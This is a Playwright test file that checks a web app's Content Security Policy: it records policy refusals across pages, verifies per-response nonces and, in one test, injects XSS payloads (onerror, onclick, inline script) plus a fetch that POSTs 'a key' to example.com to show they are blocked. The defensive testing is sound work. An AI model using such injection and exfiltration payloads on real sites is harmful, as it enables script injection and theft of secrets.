import { expect, type Page, test } from "@playwright/test";
import { flick, joinDemo, openDemo, sprayed } from "./play";

/** Collects everything the browser refused because of our own policy. */
async function refusals(page: Page): Promise<string[]> {
  const seen: string[] = [];
  await page.exposeFunction("refusedByPolicy", (what: string) => seen.push(what));
  await page.addInitScript(() => {
    document.addEventListener("securitypolicyviolation", (event) => {
      Reflect.get(window, "refusedByPolicy")(`${event.effectiveDirective} ${event.blockedURI}`);
    });
  });
  return seen;
}

test("no page needs anything the policy forbids", async ({ page }) => {
  const refused = await refusals(page);
  const paths = [
    "/",
    "/app",
    "/how",
    "/docs",
    "/under-the-hood",
    "/evidence",
    "/credits",
    "/app/host",
    "/app/receive",
    "/app/recover",
    "/nowhere",
  ];
  for (const path of paths) {
    await page.goto(path);
    await expect(page.getByRole("heading").first()).toBeVisible();
  }
  const code = await openDemo(page);
  await flick(page, 5);
  await expect(page.getByText("Landed in the hall")).toBeVisible();
  for (const path of [`/hall/${code}`, `/app/r/${code}`, `/app/host/${code}`]) {
    await page.goto(path);
    await expect(page.getByRole("heading").first()).toBeVisible();
  }
  await joinDemo(page, code, "Aunty Ronke");
  await flick(page, 5);
  await sprayed(page, "$5");
  expect(refused).toEqual([]);
});

test("a script that isn't ours doesn't run, and nothing is sent elsewhere", async ({ page }) => {
  const refused = await refusals(page);
  await page.goto("/app/host");
  const sent = await page.evaluate(async () => {
    const inline = document.createElement("div");
    inline.innerHTML = `<img src="data:," onerror="window.stolen = true"><b onclick="window.stolen = true">x</b>`;
    document.body.append(inline);
    inline.querySelector("b")?.click();
    // Written into the page, as a hole in it would do. One a trusted script makes is another matter.
    document.body.insertAdjacentHTML("beforeend", "<script>window.stolen = true</script>");
    return fetch("https://example.com/", { method: "POST", body: "a key" }).then(
      () => "sent",
      () => "refused",
    );
  });
  expect(sent).toBe("refused");
  await expect.poll(() => refused.some((one) => one.startsWith("script-src"))).toBe(true);
  expect(refused.some((one) => one.startsWith("connect-src https://example.com"))).toBe(true);
  expect(await page.evaluate(() => "stolen" in window)).toBe(false);
});

test("every answer has a number of its own", async ({ request }) => {
  const nonces = await Promise.all(
    [1, 2, 3].map(async () => {
      const reply = await request.get("/");
      return /'nonce-([^']+)'/.exec(reply.headers()["content-security-policy"] ?? "")?.[1];
    }),
  );
  expect(new Set(nonces).size).toBe(3);
  expect(nonces).not.toContain(undefined);
});
